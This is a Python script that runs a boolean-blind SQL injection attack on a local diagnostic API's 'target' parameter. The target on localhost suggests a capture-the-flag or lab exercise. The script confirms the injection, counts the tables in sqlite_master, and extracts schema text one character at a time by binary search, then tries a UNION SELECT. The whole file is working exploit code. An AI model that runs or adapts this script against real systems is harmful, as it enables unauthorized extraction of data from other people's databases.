import urllib.request
import urllib.parse

base_url = "http://127.0.0.1:26787/api/diagnose"

def query(payload):
    """Send a request and return True if the ping succeeded (rows returned), False otherwise."""
    url = base_url + "?target=" + urllib.parse.quote("127.0.0.1' " + payload + "--")
    try:
        resp = urllib.request.urlopen(url, timeout=5)
        data = resp.read().decode()
        return "PING 127.0.0.1" in data
    except:
        return False

def test_raw(payload):
    url = base_url + "?target=" + urllib.parse.quote("127.0.0.1' " + payload + "--")
    try:
        resp = urllib.request.urlopen(url, timeout=5)
        return resp.read().decode()
    except Exception as e:
        return f"ERROR: {e}"

# First confirm Boolean blind works
print("AND 1=1:", query("AND 1=1"))
print("AND 1=2:", query("AND 1=2"))
print("EXISTS(sqlite_master):", query("AND EXISTS(SELECT 1 FROM sqlite_master)"))

# Get list of tables from sqlite_master
# First, count tables
print("\n--- Enumerating schema ---")

# Get number of tables
for i in range(1, 10):
    result = query(f"AND (SELECT COUNT(*) FROM sqlite_master WHERE type='table')={i}")
    if result:
        print(f"Number of tables: {i}")
        break

# Get length of each table name - but let's just extract sql directly
# Get length of sql for first table
print("\nExtracting sql from sqlite_master...")

def extract_string_length(query_prefix):
    """Extract length of a string result."""
    for length in range(1, 200):
        if query(f"AND LENGTH({query_prefix})={length}"):
            return length
    return None

def extract_char(query_prefix, pos):
    """Extract a single character via binary search."""
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if query(f"AND UNICODE(SUBSTR({query_prefix},{pos},1))>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)

def extract_string(query_prefix, max_len=200):
    length = extract_string_length(query_prefix)
    if length is None:
        return "UNKNOWN_LENGTH"
    result = ""
    for pos in range(1, length + 1):
        result += extract_char(query_prefix, pos)
    return result

# Get CREATE TABLE statements
print("\nTrying UNION approach first...")
print("Raw test UNION SELECT 1:")
print(test_raw("UNION SELECT 1"))

